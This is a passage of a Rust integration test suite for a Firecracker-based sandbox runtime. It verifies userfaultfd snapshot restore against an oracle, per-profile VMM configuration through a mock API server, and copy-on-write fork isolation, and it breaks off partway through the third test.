#![forbid(unsafe_code)]
#![cfg(unix)]
//! Hard Correctness Oracle & Chaos test suite for Wave 4 kernel/VMM/storage/UFFD layers.
//!
//! Covers:
//! 1. 5-generation packed incremental diffs + `MemorySnapshotView` + `mabox-uffd`
//!    fault resolution (multi-region MMIO split, batched prefetch, `EEXIST` retry/wake,
//!    explicit zero-page overwrites, and `UFFD_EVENT_REMOVE` / `virtio-balloon`
//!    `MADV_DONTNEED` zero-page semantics) verified bit-for-bit against an oracle.
//! 2. Per-profile VMM trimming (`micro-tool` vs `coding-agent` vs Golden Snapshot
//!    fast-clone) verified against captured Firecracker API payloads.
//! 3. Zero-copy read-only CAS memory restore (`owns_memory_file == false`) +
//!    copy-on-write fork rootfs isolation ensuring `destroy()` never deletes immutable CAS blobs.
//! 4. Chaos failure injection: missing golden snapshot falls back cleanly to cold-boot,
//!    while bit-flipped CAS blobs fail closed with `StorageError::CorruptBlob`.

use std::collections::HashMap;
use std::fs::{self, OpenOptions};
use std::io::{self, BufRead, BufReader, Read, Seek, SeekFrom, Write};
use std::os::unix::fs::PermissionsExt;
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::{Path, PathBuf};
use std::sync::mpsc;
use std::thread;
use std::time::{Duration, Instant};

use mabox_control::{GoldenSnapshotRef, ProfileCatalog, RuntimeProfile, SandboxPolicy};
use mabox_core::{SandboxId, SandboxSpec};
use mabox_node::{
    CheckpointRef, FirecrackerRuntime, FirecrackerRuntimeConfig, FirecrackerRuntimeError,
    RuntimeControl,
};
use mabox_storage::{LayerStore, MemoryReadKind, MemorySnapshotView, StorageError};
use mabox_uffd::{
    DEFAULT_PAGE_SIZE, FaultResolution, GuestRegionUffdMapping, PageContent, PageSource,
    RegionBitmap, UffdOpError, UffdOps, UffdRegionMap, UffdStats, clear_range, mark_removed_range,
    resolve_fault_with_removed_ops,
};

const PAGE: usize = DEFAULT_PAGE_SIZE;
const REGION_A_BASE: u64 = 0x7000_0000_0000;
const REGION_B_BASE: u64 = 0x7000_1000_0000;

fn unique_temp_dir(label: &str) -> PathBuf {
    static COUNTER: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let seq = COUNTER.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let base = {
        let tmp = std::env::temp_dir();
        if tmp.as_os_str().len() > 32 && Path::new("/tmp").is_dir() {
            PathBuf::from("/tmp")
        } else {
            tmp
        }
    };
    let dir = base.join(format!("mo-{label}-{}-{seq}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

/// Deterministic PRNG (`xorshift64*`) page content generator.
fn make_page(seed: u64, page_index: usize) -> Vec<u8> {
    let mut state = seed
        ^ u64::try_from(page_index)
            .unwrap_or(0)
            .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        ^ 0xA076_1D64_78BD_642F;
    if state == 0 {
        state = 0xDEAD_BEEF_CAFE_BABE;
    }
    let mut out = vec![0_u8; PAGE];
    for (i, byte) in out.iter_mut().enumerate() {
        let pos = u64::try_from(i).unwrap_or(0);
        state ^= pos.rotate_left(13);
        state ^= state >> 12;
        state ^= state << 25;
        state ^= state >> 27;
        let mixed = state.wrapping_mul(0x2545_F491_4F6C_DD1D);
        *byte = u8::try_from(mixed & 0xFF).unwrap_or(0);
    }
    // Ensure a generated data page is never accidentally all-zero.
    out[0] |= 0x01;
    out
}

/// Writes a sparse diff file containing ONLY the listed `(extent_start_page, extent_bytes)`
/// entries while preserving exact logical length `total_bytes` (holes stay sparse
/// on both 16 KiB Apple Silicon APFS and 4 KiB Linux ext4/xfs/tmpfs).
fn write_sparse_diff_file(path: &Path, total_bytes: u64, extents: &[(usize, &[u8])]) {
    let mut file = OpenOptions::new()
        .create(true)
        .truncate(true)
        .read(true)
        .write(true)
        .open(path)
        .expect("create sparse diff file");
    let sentinel_offset = total_bytes.max(16 * 1024 * 1024);
    file.seek(SeekFrom::Start(sentinel_offset))
        .expect("seek sparse sentinel");
    file.write_all(&[1_u8]).expect("write sparse sentinel");
    file.sync_all().expect("sync sparse sentinel");

    for (start_page, bytes) in extents {
        assert_eq!(bytes.len() % PAGE, 0);
        let offset = u64::try_from(start_page * PAGE).expect("offset fits u64");
        file.seek(SeekFrom::Start(offset))
            .expect("seek sparse diff");
        file.write_all(bytes).expect("write sparse extent");
    }
    file.sync_all().expect("sync sparse diff");
    file.set_len(total_bytes).expect("set sparse length");
}

struct ViewPageSource {
    view: MemorySnapshotView,
}

impl PageSource for ViewPageSource {
    fn logical_bytes(&self) -> u64 {
        self.view.logical_bytes()
    }

    fn read_range(&self, offset: u64, buf: &mut [u8]) -> io::Result<PageContent> {
        match self.view.read_at(offset, buf) {
            Ok(MemoryReadKind::Zero) => Ok(PageContent::Zero),
            Ok(MemoryReadKind::Data) => Ok(PageContent::Data),
            Err(error) => Err(io::Error::other(error.to_string())),
        }
    }
}

/// Simulated guest RAM backing `UffdOps` that records every `copy_pages`,
/// `zero_pages`, and `wake_pages` call into a real byte vector so the oracle
/// can compare guest-visible memory byte-for-byte.
struct SimulatedGuestRam {
    regions: UffdRegionMap,
    ram: Vec<u8>,
    mapped: Vec<bool>,
    copy_calls: usize,
    zero_calls: usize,
    wake_calls: usize,
    inject_eexist_once_at: Option<u64>,
}

impl SimulatedGuestRam {
    fn new(regions: UffdRegionMap, total_bytes: usize) -> Self {
        let total_pages = total_bytes / PAGE;
        Self {
            regions,
            ram: vec![0xCC_u8; total_bytes],
            mapped: vec![false; total_pages],
            copy_calls: 0,
            zero_calls: 0,
            wake_calls: 0,
            inject_eexist_once_at: None,
        }
    }

    fn host_to_logical(&self, dst: u64, len: usize) -> (usize, usize) {
        let resolved = self
            .regions
            .resolve_fault(dst)
            .expect("host VA must map to region");
        let start = usize::try_from(resolved.logical_offset).expect("logical offset fits usize");
        assert!(start + len <= self.ram.len(), "write exceeded guest RAM");
        assert_eq!(start % PAGE, 0);
        assert_eq!(len % PAGE, 0);
        (start, len / PAGE)
    }

    fn simulate_madv_dontneed(&mut self, start_host_va: u64, pages: usize) {
        let (start, count) = self.host_to_logical(start_host_va, pages * PAGE);
        // Poison host bytes with 0xEE before marking unmapped; a valid UFFD
        // handler MUST zero-fill them on re-fault, never leaving 0xEE or old data.
        self.ram[start..start + count * PAGE].fill(0xEE);
        self.mapped[start / PAGE..(start / PAGE) + count].fill(false);
    }
}

impl UffdOps for SimulatedGuestRam {
    fn copy_pages(&mut self, dst: u64, data: &[u8]) -> Result<(), UffdOpError> {
        if let Some(target) = self.inject_eexist_once_at
            && target >= dst
            && target < dst + u64::try_from(data.len()).unwrap_or(0)
        {
            self.inject_eexist_once_at = None;
            return Err(UffdOpError::AlreadyMapped);
        }
        let (start, pages) = self.host_to_logical(dst, data.len());
        let first_page = start / PAGE;
        if self.mapped[first_page..first_page + pages]
            .iter()
            .any(|&m| m)
        {
            return Err(UffdOpError::AlreadyMapped);
        }
        self.ram[start..start + data.len()].copy_from_slice(data);
        self.mapped[first_page..first_page + pages].fill(true);
        self.copy_calls += 1;
        Ok(())
    }

    fn zero_pages(&mut self, dst: u64, len: usize) -> Result<(), UffdOpError> {
        let (start, pages) = self.host_to_logical(dst, len);
        let first_page = start / PAGE;
        if self.mapped[first_page..first_page + pages]
            .iter()
            .any(|&m| m)
        {
            return Err(UffdOpError::AlreadyMapped);
        }
        self.ram[start..start + len].fill(0);
        self.mapped[first_page..first_page + pages].fill(true);
        self.zero_calls += 1;
        Ok(())
    }

    fn wake_pages(&mut self, _dst: u64, _len: usize) -> Result<(), UffdOpError> {
        self.wake_calls += 1;
        Ok(())
    }
}

fn write_fake_firecracker(dir: &Path) -> PathBuf {
    let fake_fc = dir.join("fake-firecracker.sh");
    fs::write(&fake_fc, "#!/bin/sh\nsleep 30\n").expect("write fake firecracker");
    let mut perms = fs::metadata(&fake_fc).expect("stat script").permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&fake_fc, perms).expect("chmod script");
    fake_fc
}

fn read_http_request(reader: &mut BufReader<UnixStream>) -> Option<(String, Vec<u8>)> {
    let mut req_line = String::new();
    let bytes = reader.read_line(&mut req_line).expect("read request line");
    if bytes == 0 {
        return None;
    }
    let mut content_length = 0_usize;
    loop {
        let mut line = String::new();
        let n = reader.read_line(&mut line).expect("read header line");
        if n == 0 || line == "\r\n" || line == "\n" {
            break;
        }
        if let Some((name, value)) = line.split_once(':')
            && name.trim().eq_ignore_ascii_case("content-length")
        {
            content_length = value.trim().parse().expect("numeric content-length");
        }
    }
    let mut body = vec![0_u8; content_length];
    reader.read_exact(&mut body).expect("read request body");
    Some((req_line.trim().to_owned(), body))
}

/// Spawns a mock Firecracker HTTP-over-UDS server once `pid_path` appears,
/// captures all `(method_path, parsed_json)` requests until `expected_final_prefix`
/// is served, and returns them over an `mpsc` channel.
fn spawn_mock_fc_server(
    socket_path: PathBuf,
    pid_path: PathBuf,
    expected_final_prefix: &'static str,
) -> (
    thread::JoinHandle<()>,
    mpsc::Receiver<Vec<(String, serde_json::Value)>>,
) {
    let (tx, rx) = mpsc::channel();
    let handle = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        while !pid_path.is_file() {
            assert!(
                Instant::now() < deadline,
                "timed out waiting for {}",
                pid_path.display()
            );
            thread::sleep(Duration::from_millis(5));
        }
        let listener = UnixListener::bind(&socket_path).expect("bind mock firecracker socket");
        let (stream, _) = listener.accept().expect("accept firecracker client");
        let mut reader = BufReader::new(stream);
        let mut captured = Vec::new();
        while let Some((req_line, body)) = read_http_request(&mut reader) {
            let json: serde_json::Value = if body.is_empty() {
                serde_json::Value::Null
            } else {
                serde_json::from_slice(&body).expect("valid firecracker JSON")
            };
            reader
                .get_mut()
                .write_all(b"HTTP/1.1 204 No Content\r\n\r\n")
                .expect("write 204 response");
            let done = req_line.starts_with(expected_final_prefix);
            captured.push((req_line, json));
            if done {
                break;
            }
        }
        tx.send(captured)
            .expect("send captured firecracker requests");
    });
    (handle, rx)
}

#[allow(clippy::too_many_lines)]
#[test]
fn memory_oracle_packed_diff_and_uffd_fault_handler_five_generations() {
    let root = unique_temp_dir("5gen-uffd");
    let store = LayerStore::new(root.join("store"));

    let base_rootfs_file = root.join("base.ext4");
    fs::write(&base_rootfs_file, b"oracle-base-rootfs-v1").expect("write rootfs");
    let base_blob = store
        .put_file(&base_rootfs_file)
        .expect("import base rootfs");
    let writable = store
        .create_writable_layer("oracle-sb", &base_blob.digest)
        .expect("create writable rootfs");
    let vmstate_file = root.join("vmstate.bin");
    fs::write(&vmstate_file, b"oracle-vmstate-v1").expect("write vmstate");

    // 512 x 4 KiB guest pages = 2 MiB logical guest RAM.
    // Diff extents are 16 KiB (4 x 4 KiB pages) aligned so sparse holes are
    // exact on both 4 KiB Linux ext4/tmpfs and 16 KiB Apple Silicon APFS,
    // while UFFD faults and MADV_DONTNEED removals operate at 4 KiB granularity.
    let extent_pages = 4_usize;
    let total_pages = 512_usize;
    let low_region_pages = 384_usize;
    let high_region_pages = 128_usize;
    let total_bytes = u64::try_from(total_pages * PAGE).expect("fits u64");
    let mut oracle_ram = vec![0_u8; total_pages * PAGE];

    // Generation 0 (Full snapshot): mix of PRNG pages, 16 KiB zero extents,
    // and a 64 KiB (16-page) contiguous zero span (pages 320..336) so batched
    // prefetch exercises UFFDIO_ZEROPAGE optimization.
    for page_idx in 0..total_pages {
        if !(320..336).contains(&page_idx) && !(page_idx / extent_pages).is_multiple_of(4) {
            let data = make_page(0x1000, page_idx);
            oracle_ram[page_idx * PAGE..(page_idx + 1) * PAGE].copy_from_slice(&data);
        }
    }
    let gen0_mem = root.join("gen0.mem");
    fs::write(&gen0_mem, &oracle_ram).expect("write gen0 full mem");
    let m0 = store
        .commit_checkpoint(
            "oracle-sb",
            "cp-0",
            &base_blob.digest,
            &writable.path,
            &vmstate_file,
            &gen0_mem,
        )
        .expect("commit gen0 full checkpoint");
    assert_eq!(m0.memory_layers.len(), 0);

    // Generations 1..=4 (Packed incremental diffs):
    // - Overlapping writes to test last-writer-wins coalescing
    // - Explicit overwrite of non-zero extents with all-zero bytes (pages 20..24 in gen2, 388..392 in gen4)
    // - Sparse holes untouched across generations
    let mut prev_cp = "cp-0".to_owned();
    let gen_mutations: [Vec<(usize, Option<u64>)>; 4] = [
        // gen1: mutate scattered 16 KiB extents across Region A (0..384) & Region B (384..512)
        vec![
            (0, Some(0x2001)),
            (20, Some(0x2002)),
            (68, Some(0x2003)),
            (252, Some(0x2004)),
            (384, Some(0x2005)),
            (508, Some(0x2006)),
        ],
        // gen2: overlap 20..24 -> explicit ALL ZERO; overlap 68..72 -> new PRNG; add 128..140 & 400..404
        vec![
            (20, None),
            (68, Some(0x3001)),
            (128, Some(0x3002)),
            (132, Some(0x3003)),
            (136, Some(0x3004)),
            (400, Some(0x3005)),
        ],
        // gen3: overlap 132..136 & 384..388; touch 380..384 (end of Region A) & 388..392
        vec![
            (132, Some(0x4001)),
            (380, Some(0x4002)),
            (384, Some(0x4003)),
            (388, Some(0x4004)),
        ],
        // gen4: overwrite 388..392 back to explicit ALL ZERO; re-dirty 0..4, 256..260 & 508..512
        vec![
            (0, Some(0x5001)),
            (256, Some(0x5002)),
            (388, None),
            (508, Some(0x5003)),
        ],
    ];

    let mut latest_manifest = m0;
    for (idx, mutations) in gen_mutations.iter().enumerate() {
        let gen_num = idx + 1;
        let cp_id = format!("cp-{gen_num}");
        let zero_extent = vec![0_u8; extent_pages * PAGE];
        let mut owned_extents: Vec<(usize, Vec<u8>)> = Vec::new();
        for &(start_page, seed_opt) in mutations {
            let bytes = match seed_opt {
                Some(seed) => {
                    let mut extent = Vec::with_capacity(extent_pages * PAGE);
                    for p in 0..extent_pages {
                        extent.extend_from_slice(&make_page(seed, start_page + p));
                    }
                    extent
                }
                None => zero_extent.clone(),
            };
            oracle_ram[start_page * PAGE..(start_page + extent_pages) * PAGE]
                .copy_from_slice(&bytes);
            owned_extents.push((start_page, bytes));
        }
        let extent_slices: Vec<(usize, &[u8])> = owned_extents
            .iter()
            .map(|(p, b)| (*p, b.as_slice()))
            .collect();
        let diff_path = root.join(format!("gen{gen_num}.diff"));
        write_sparse_diff_file(&diff_path, total_bytes, &extent_slices);
        latest_manifest = store
            .commit_incremental_checkpoint(
                "oracle-sb",
                &cp_id,
                "oracle-sb",
                &prev_cp,
                &base_blob.digest,
                &writable.path,
                &vmstate_file,
                &diff_path,
            )
            .expect("commit packed incremental checkpoint");
        // Verify every incremental generation used a single packed CAS blob!
        let last_layer = latest_manifest
            .memory_layers
            .last()
            .expect("incremental layer present");
        assert!(
            last_layer.packed_blob.is_some(),
            "gen{gen_num} incremental layer must use packed_blob"
        );
        prev_cp = cp_id;
    }
    assert_eq!(latest_manifest.memory_layers.len(), 4);

    // 1) Verify ephemeral zero-fsync materialization matches oracle bit-for-bit.
    let prepared_file = store
        .prepare_checkpoint_as("oracle-file-check", "oracle-sb", "cp-4")
        .expect("prepare checkpoint for ephemeral file check");
    let ephemeral_mem = root.join("ephemeral.mem");
    store
        .finish_prepared_checkpoint_ephemeral_to(prepared_file, &ephemeral_mem)
        .expect("finish ephemeral checkpoint");
    let materialized = fs::read(&ephemeral_mem).expect("read ephemeral mem");
    assert_eq!(materialized.len(), oracle_ram.len());
    for page_idx in 0..total_pages {
        let got = &materialized[page_idx * PAGE..(page_idx + 1) * PAGE];
        let want = &oracle_ram[page_idx * PAGE..(page_idx + 1) * PAGE];
        assert_eq!(
            got,
            want,
            "ephemeral 5-gen materialization mismatch at page {page_idx} (got[0..8]={:?}, want[0..8]={:?})",
            &got[..8],
            &want[..8]
        );
    }
    store
        .unpin_owner("oracle-file-check")
        .expect("unpin file check");

    // 2) Verify MemorySnapshotView + mabox-uffd fault handler across 2 split guest regions.
    let view = store
        .open_memory_snapshot_view(&latest_manifest)
        .expect("open 5-gen MemorySnapshotView");
    assert_eq!(view.logical_bytes(), total_bytes);
    assert_eq!(view.layer_count(), 4);
    let source = ViewPageSource { view };

    // Split 512 pages into Region A (384 pages = 1.5 MiB) + Region B (128 pages = 512 KiB).
    let region_map = UffdRegionMap::new(vec![
        GuestRegionUffdMapping {
            base_host_virt_addr: REGION_A_BASE,
            size: low_region_pages * PAGE,
            offset: 0,
            page_size: Some(PAGE),
        },
        GuestRegionUffdMapping {
            base_host_virt_addr: REGION_B_BASE,
            size: high_region_pages * PAGE,
            offset: u64::try_from(low_region_pages * PAGE).expect("fits u64"),
            page_size: Some(PAGE),
        },
    ])
    .expect("valid 2-region guest map");
    let bitmaps = RegionBitmap::for_regions(&region_map);
    let removed_bitmaps = RegionBitmap::for_regions(&region_map);
    let stats = UffdStats::new();
    let mut ops = SimulatedGuestRam::new(region_map.clone(), total_pages * PAGE);

    // Inject a batched EEXIST collision on page 80 to verify single-page retry!
    ops.inject_eexist_once_at = Some(REGION_A_BASE + u64::try_from(80 * PAGE).expect("u64"));

    // Fault pages in a scrambled order covering both regions (including zero-overwritten
    // pages 20..24 & 388..392, EEXIST page 80, and region boundaries 383 / 384 / 511).
    let mut fault_order: Vec<usize> = (0..total_pages).collect();
    // Deterministic permutation: step by 37 mod 512 (gcd(37, 512) == 1).
    fault_order.sort_by_key(|&p| (p * 37 + 11) % total_pages);

    for page_idx in fault_order {
        let host_va = if page_idx < low_region_pages {
            REGION_A_BASE + u64::try_from(page_idx * PAGE).expect("u64") + 13 // unaligned fault addr
        } else {
            REGION_B_BASE + u64::try_from((page_idx - low_region_pages) * PAGE).expect("u64") + 7
        };
        let res = resolve_fault_with_removed_ops(
            &region_map,
            &bitmaps,
            &removed_bitmaps,
            &source,
            &mut ops,
            &stats,
            host_va,
            8,
        )
        .expect("fault must resolve cleanly");
        assert!(matches!(
            res,
            FaultResolution::Copied { .. }
                | FaultResolution::Zeroed { .. }
                | FaultResolution::AlreadyMapped { .. }
        ));
    }

    assert_eq!(
        ops.ram, oracle_ram,
        "UFFD-populated guest RAM across 5 generations and 2 regions must match oracle bit-for-bit"
    );
    assert!(ops.copy_calls > 0, "expected real UFFDIO_COPY batches");
    assert!(
        ops.zero_calls > 0,
        "expected real UFFDIO_ZEROPAGE optimizations"
    );
    assert!(
        ops.wake_calls > 0,
        "expected already-mapped wake_pages calls"
    );

    // 3) Explicitly verify zero-overwritten pages 20..24 and 388..392 are all zero in guest RAM.
    assert!(
        ops.ram[20 * PAGE..24 * PAGE].iter().all(|&b| b == 0),
        "gen2 zero-overwritten pages 20..24 must be all zero"
    );
    assert!(
        ops.ram[388 * PAGE..392 * PAGE].iter().all(|&b| b == 0),
        "gen4 zero-overwritten pages 388..392 must be all zero"
    );

    // 4) Simulate virtio-balloon MADV_DONTNEED (UFFD_EVENT_REMOVE) on 4 KiB non-zero pages [69, 71).
    //    Re-faulting them MUST serve zeroes via UFFDIO_ZEROPAGE, NEVER resurrecting gen2 PRNG bytes!
    let remove_start = REGION_A_BASE + u64::try_from(69 * PAGE).expect("u64");
    let remove_end = REGION_A_BASE + u64::try_from(71 * PAGE).expect("u64");
    let cleared = clear_range(&region_map, &bitmaps, remove_start, remove_end);
    let marked = mark_removed_range(&region_map, &removed_bitmaps, remove_start, remove_end);
    assert_eq!(cleared, 2);
    assert_eq!(marked, 2);
    ops.simulate_madv_dontneed(remove_start, 2);

    let zero_before = ops.zero_calls;
    let copy_before = ops.copy_calls;
    let removed_res = resolve_fault_with_removed_ops(
        &region_map,
        &bitmaps,
        &removed_bitmaps,
        &source,
        &mut ops,
        &stats,
        remove_start,
        8,
    )
    .expect("removed page fault should succeed");
    assert_eq!(
        removed_res,
        FaultResolution::Zeroed {
            addr: remove_start,
            pages: 2,
            page_size: PAGE,
        }
    );
    assert_eq!(
        ops.copy_calls, copy_before,
        "removed page must never call copy_pages"
    );
    assert_eq!(ops.zero_calls, zero_before + 1);
    assert!(
        ops.ram[69 * PAGE..71 * PAGE].iter().all(|&b| b == 0),
        "MADV_DONTNEED removed pages must read back all-zero, not stale snapshot bytes"
    );
    let snap = stats.snapshot();
    assert_eq!(snap.errors, 0, "UFFD oracle must record zero errors");

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn profile_trimming_dispatches_per_workload_vmm_and_golden_snapshot() {
    let root = unique_temp_dir("profiles-vmm");
    let fake_fc = write_fake_firecracker(&root);
    let default_kernel = root.join("vmlinux-default");
    let micro_kernel = root.join("vmlinux-micro");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&default_kernel, b"default-kernel").expect("write default kernel");
    fs::write(&micro_kernel, b"micro-kernel").expect("write micro kernel");
    fs::write(&rootfs, b"profile-rootfs-bytes").expect("write rootfs");

    let mut catalog = ProfileCatalog::builtin();
    let mut micro = catalog
        .get("micro-tool")
        .expect("builtin micro-tool")
        .clone();
    micro.kernel_ref = Some(micro_kernel.display().to_string());
    micro.boot_args = Some("console=ttyS0 quiet panic=1 init=/micro-init".to_owned());
    catalog.upsert(micro).expect("upsert micro-tool");

    let golden_profile = RuntimeProfile {
        name: "fast-golden".to_owned(),
        description: "Pre-warmed golden snapshot clone".to_owned(),
        rootfs_ref: Some(rootfs.display().to_string()),
        kernel_ref: None,
        golden_snapshot: Some(GoldenSnapshotRef {
            source_sandbox: "golden-template".to_owned(),
            checkpoint_id: "cp-gold-v1".to_owned(),
            working_set: None,
        }),
        boot_args: None,
        default_vcpu_count: 1,
        default_cpu_burst_vcpus: None,
        default_memory_mib: 256,
        default_disk_size_mib: None,
        max_vcpu_count: Some(4),
        max_memory_mib: Some(2048),
        max_disk_size_mib: None,
        default_hard_ttl_ms: None,
        default_autopause_idle_ttl_ms: None,
        default_ephemeral: false,
        track_dirty_pages: true,
        evict_on_pause: true,
        prefer_uffd: false,
        balloon_mib: None,
        default_network_egress: None,
        smt: None,
        drive_io_engine: None,
        rootfs_cache_type: None,
        huge_pages: None,
        disk_bandwidth_mib_s: None,
        disk_iops_limit: None,
        pin_physical_cores: None,
        guest_page_cache_reclaim: None,
        required_capabilities: Vec::new(),
    };
    catalog.upsert(golden_profile).expect("upsert fast-golden");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &default_kernel, root.join("state"));
    config.uffd_lazy_memory = false;
    config.profiles = catalog;
    let mut runtime = FirecrackerRuntime::new(config);

    // Pre-commit a real Golden Snapshot checkpoint into runtime.storage().
    let base_blob = runtime
        .storage()
        .put_file(&rootfs)
        .expect("import golden rootfs");
    let golden_writable = runtime
        .storage()
        .create_writable_layer("golden-template", &base_blob.digest)
        .expect("create golden writable");
    let golden_vmstate = root.join("golden.vmstate");
    let golden_mem = root.join("golden.mem");
    fs::write(&golden_vmstate, b"golden-vmstate-v1").expect("write golden vmstate");
    fs::write(&golden_mem, vec![0x42_u8; 4 * PAGE]).expect("write golden mem");
    runtime
        .storage()
        .commit_checkpoint(
            "golden-template",
            "cp-gold-v1",
            &base_blob.digest,
            &golden_writable.path,
            &golden_vmstate,
            &golden_mem,
        )
        .expect("commit golden snapshot");
    runtime
        .storage()
        .unpin_owner("golden-template")
        .expect("unpin golden template");

    let base_spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // Case 1: micro-tool profile -> trimmed kernel, trimmed boot_args, track_dirty_pages=false, NO balloon.
    let micro_id = SandboxId::new("prof-micro").expect("valid id");
    let micro_dir = root.join("state/sandboxes/prof-micro");
    let (srv1, rx1) = spawn_mock_fc_server(
        micro_dir.join("firecracker.sock"),
        micro_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let micro_policy = SandboxPolicy {
        profile: Some("micro-tool".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&micro_id, &base_spec, &micro_policy)
        .expect("launch micro-tool");
    srv1.join().expect("micro mock server exit");
    let micro_reqs: HashMap<String, serde_json::Value> =
        rx1.recv().expect("micro requests").into_iter().collect();
    assert_eq!(
        micro_reqs["PUT /boot-source HTTP/1.1"]["kernel_image_path"],
        micro_kernel.display().to_string()
    );
    assert_eq!(
        micro_reqs["PUT /boot-source HTTP/1.1"]["boot_args"],
        "console=ttyS0 quiet panic=1 init=/micro-init"
    );
    assert_eq!(
        micro_reqs["PUT /machine-config HTTP/1.1"]["track_dirty_pages"],
        false
    );
    assert!(
        !micro_reqs.contains_key("PUT /balloon HTTP/1.1"),
        "micro-tool profile must trim virtio-balloon"
    );
    runtime.destroy(&micro_id).expect("destroy micro-tool");

    // Case 2: coding-agent profile -> track_dirty_pages=true, balloon enabled & clamped < memory_mib (256)!
    let coding_id = SandboxId::new("prof-coding").expect("valid id");
    let coding_dir = root.join("state/sandboxes/prof-coding");
    let (srv2, rx2) = spawn_mock_fc_server(
        coding_dir.join("firecracker.sock"),
        coding_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let coding_policy = SandboxPolicy {
        profile: Some("coding-agent".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&coding_id, &base_spec, &coding_policy)
        .expect("launch coding-agent");
    srv2.join().expect("coding mock server exit");
    let coding_reqs: HashMap<String, serde_json::Value> =
        rx2.recv().expect("coding requests").into_iter().collect();
    assert_eq!(
        coding_reqs["PUT /boot-source HTTP/1.1"]["kernel_image_path"],
        default_kernel.display().to_string()
    );
    assert_eq!(
        coding_reqs["PUT /machine-config HTTP/1.1"]["track_dirty_pages"],
        true
    );
    let balloon = coding_reqs
        .get("PUT /balloon HTTP/1.1")
        .expect("coding-agent must attach virtio-balloon");
    assert_eq!(balloon["free_page_reporting"], true);
    let balloon_mib = balloon["amount_mib"].as_u64().expect("balloon amount_mib");
    assert!(
        balloon_mib < u64::from(base_spec.memory_mib),
        "balloon amount_mib ({balloon_mib}) must be clamped strictly below guest memory_mib ({})",
        base_spec.memory_mib
    );
    runtime.destroy(&coding_id).expect("destroy coding-agent");

    // Case 3: fast-golden profile -> skips cold boot and executes PUT /snapshot/load + PATCH /vm!
    let golden_id = SandboxId::new("prof-golden").expect("valid id");
    let golden_dir = root.join("state/sandboxes/prof-golden");
    let (srv3, rx3) = spawn_mock_fc_server(
        golden_dir.join("firecracker.sock"),
        golden_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    let golden_policy = SandboxPolicy {
        profile: Some("fast-golden".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&golden_id, &base_spec, &golden_policy)
        .expect("launch via golden snapshot clone");
    srv3.join().expect("golden mock server exit");
    let golden_reqs = rx3.recv().expect("golden requests");
    let methods: Vec<&str> = golden_reqs.iter().map(|(m, _)| m.as_str()).collect();
    assert_eq!(
        methods,
        vec!["PUT /snapshot/load HTTP/1.1", "PATCH /vm HTTP/1.1"],
        "golden profile must fast-clone via snapshot/load instead of cold boot"
    );
    runtime.destroy(&golden_id).expect("destroy golden clone");

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn cow_fork_isolation_and_zero_copy_cas_immutability() {
    let root = unique_temp_dir("cow-zerocopy");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"kernel").expect("write kernel");
    fs::write(&rootfs, b"base-rootfs-immutable-payload").expect("write rootfs");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.uffd_lazy_memory = false; // Explicitly exercise Tier 3 zero-copy read-only CAS File!
    let mut runtime = FirecrackerRuntime::new(config);

    // Commit a Full checkpoint (no memory_layers) for parent-sb.
    let base_blob = runtime
        .storage()
        .put_file(&rootfs)
        .expect("import base rootfs");
    let seed_writable = runtime
        .storage()
        .create_writable_layer("parent-seed", &base_blob.digest)
        .expect("seed writable");
    let vmstate = root.join("parent.vmstate");
    let mem = root.join("parent.mem");
    let mem_payload = vec![0x7A_u8; 8 * PAGE];
    fs::write(&vmstate, b"parent-vmstate").expect("write vmstate");
    fs::write(&mem, &mem_payload).expect("write mem");
    let manifest = runtime
        .storage()
        .commit_checkpoint(
            "parent-sb",
            "cp-full",
            &base_blob.digest,
            &seed_writable.path,
            &vmstate,
            &mem,
        )
        .expect("commit parent full checkpoint");
    runtime
        .storage()
        .unpin_owner("parent-seed")
        .expect("unpin seed");

    let cas_mem_path = runtime
        .storage()
        .resolve(&manifest.memory.as_ref().expect("memory").digest)
        .expect("resolve immutable CAS memory blob");

    // Restore parent-sb and fork child-sb from parent-sb/cp-full.
    let parent_id = SandboxId::new("parent-sb").expect("valid id");
    let child_id = SandboxId::new("child-sb").expect("valid id");
    let parent_dir = root.join("state/sandboxes/parent-sb");
    let child_dir = root.join("state/sandboxes/child-sb");

    let (p_srv, p_rx) = spawn_mock_fc_server(
        parent_dir.join("firecracker.sock"),
        parent_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime
        .restore(&parent_id, &CheckpointRef::new("cp-full"))
        .expect("restore parent-sb");
    p_srv.join().expect("parent server exit");
    let p_load = &p_rx.recv().expect("parent reqs")[0].1;

    let (c_srv, c_rx) = spawn_mock_fc_server(
        child_dir.join("firecracker.sock"),
        child_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    runtime
        .restore_from(&child_id, "parent-sb", &CheckpointRef::new("cp-full"))
        .expect("fork child-sb");
    c_srv.join().expect("child server exit");
    let c_load = &c_rx.recv().expect("child reqs")[0].1;

    // Both parent and child MUST point directly at the immutable CAS memory blob (0 copy!).
    let p_backend_path = PathBuf::from(
        p_load["mem_backend"]["backend_path"]
            .as_str()
            .expect("parent backend_path string"),
    );
    let c_backend_path = PathBuf::from(
